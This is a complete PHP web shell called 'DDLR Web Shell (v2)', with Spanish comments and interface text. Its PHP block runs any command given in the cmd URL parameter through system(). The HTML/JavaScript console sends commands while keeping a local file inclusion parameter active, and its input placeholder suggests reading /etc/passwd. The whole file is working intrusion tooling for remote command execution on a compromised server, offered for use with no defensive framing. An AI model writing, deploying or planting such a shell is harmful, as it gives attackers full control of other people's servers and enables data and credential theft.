<?php
// Solo ejecutamos si viene el parámetro cmd
if(isset($_GET['cmd'])){
    echo "<pre style='background:#111; color:#0f0; padding:10px;'>";
    // 2>&1 captura errores de comandos del sistema
    system($_GET['cmd'] . ' 2>&1');
    echo "</pre>";
}
?>
<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>DDLR Console v2</title>
    <style>
        body { font-family: 'Courier New', monospace; background: #1e1e1e; color: #d4d4d4; padding: 20px; }
        h2 { color: #569cd6; border-bottom: 2px solid #333; padding-bottom: 10px; }
        input[type="text"] { width: 70%; padding: 12px; background: #252526; color: #ce9178; border: 1px solid #3c3c3c; border-radius: 4px; font-size: 16px; }
        button { padding: 12px 24px; background: #0e639c; color: white; border: none; border-radius: 4px; cursor: pointer; font-weight: bold; }
        button:hover { background: #1177bb; }
        #result { margin-top: 20px; background: #000; padding: 15px; border-radius: 4px; min-height: 100px; border: 1px solid #333; }
        .error { color: #f48771; }
        .info { color: #608b4e; font-size: 12px; }
    </style>
</head>
<body>
    <h2>DDLR Web Shell (v2)</h2>
    <p class="info">Ejecuta comandos manteniendo el LFI activo. Los errores se muestran en rojo.</p>
    
    <form id="cmdForm">
        <input type="text" id="cmdInput" placeholder="Ej: ls -la, whoami, cat /etc/passwd" autofocus>
        <button type="submit">Ejecutar</button>
    </form>

    <div id="result"></div>

    <script>
        document.getElementById('cmdForm').addEventListener('submit', async function(e) {
            e.preventDefault();
            
            const cmd = document.getElementById('cmdInput').value;
            const resultDiv = document.getElementById('result');
            
            if (!cmd) return;

            resultDiv.innerHTML = "<p style='color:yellow'>⏳ Ejecutando...</p>";

            // Detectamos la URL actual para no perder el LFI (page=...)
            const urlParams = new URLSearchParams(window.location.search);
            urlParams.set('cmd', cmd);
            
            // Construimos la URL con el LFI + el comando
            const fetchUrl = window.location.pathname + '?' + urlParams.toString();

            try {
                const response = await fetch(fetchUrl);
                if (!response.ok) throw new Error(`HTTP Error: ${response.status}`);
                
                const html = await response.text();
                const parser = new DOMParser();
                const doc = parser.parseFromString(html, 'text/html');
                const pre = doc.querySelector('pre');

                if (pre) {
                    resultDiv.innerHTML = pre.outerHTML;
                } else {
                    // Si no hay <pre>, mostramos un error más útil
                    resultDiv.innerHTML = "<p class='error'>⚠️ No hubo salida. Posibles causas:</p><ul>" +
                        "<li>El comando no existe.</li>" +
                        "<li>No tienes permisos para ejecutarlo.</li>" +
                        "<li>El LFI (parámetro page) no está funcionando en esta petición.</li>" +
                        "</ul>";
                }
            } catch (err) {
                resultDiv.innerHTML = `<p class='error'>❌ Error de conexión: ${err.message}</p>`;
            }
        });
    </script>
</body>
</html>
